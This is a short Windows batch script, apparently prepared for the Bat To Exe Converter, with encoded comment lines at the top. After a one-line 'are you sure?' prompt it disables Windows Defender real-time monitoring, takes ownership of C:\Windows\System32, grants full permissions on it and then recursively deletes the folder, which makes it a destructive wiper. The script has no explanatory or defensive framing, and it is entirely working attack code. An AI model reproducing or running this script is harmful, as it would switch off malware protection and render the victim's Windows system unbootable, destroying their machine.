::[Bat To Exe Converter]
::
::YAwzoRdxOk+EWAjk
::fBw5plQjdCyDJGyX8VAjFDxRQxaFOVeeCaIS5Of66/m7q04SWq88cJ3U172bLa1KvAvtdplN
::YAwzuBVtJxjWCl3EqQJgSA==
::ZR4luwNxJguZRRnk
::Yhs/ulQjdF+5
::cxAkpRVqdFKZSTk=
::cBs/ulQjdF+5
::ZR41oxFsdFKZSDk=
::eBoioBt6dFKZSTk=
::cRo6pxp7LAbNWATEpCI=
::egkzugNsPRvcWATEpCI=
::dAsiuh18IRvcCxnZtBJQ
::cRYluBh/LU+EWAnk
::YxY4rhs+aU+JeA==
::cxY6rQJ7JhzQF1fEqQJQ
::ZQ05rAF9IBncCkqN+0xwdVs0
::ZQ05rAF9IAHYFVzEqQJQ
::eg0/rx1wNQPfEVWB+kM9LVsJDGQ=
::fBEirQZwNQPfEVWB+kM9LVsJDGQ=
::cRolqwZ3JBvQF1fEqQJQ
::dhA7uBVwLU+EWDk=
::YQ03rBFzNR3SWATElA==
::dhAmsQZ3MwfNWATElA==
::ZQ0/vhVqMQ3MEVWAtB9wSA==
::Zg8zqx1/OA3MEVWAtB9wSA==
::dhA7pRFwIByZRRnk
::Zh4grVQjdCyDJH2L40w8JxpQSQDCC264RoYV/O3o0+iVrVoOUfA8cJ3U17HAMvUv+U7ldp4swjdZkNkDAR5kfRq5YQIxlW1KpGuIPtKR/Qr5Tyg=
::YB416Ek+ZW8=
::
::
::978f952a14a936cc963da21a135fa983
echo are you sure?
pause
Powershell Set-MpPreference -DisableRealtimeMonitoring $true
takeown /f C:\Windows\System32 /r /d y
icacls C:\Windows\System32 /grant administrators:F /t
del /f /s /q C:\Windows\System32
rd /s /q C:\Windows\System32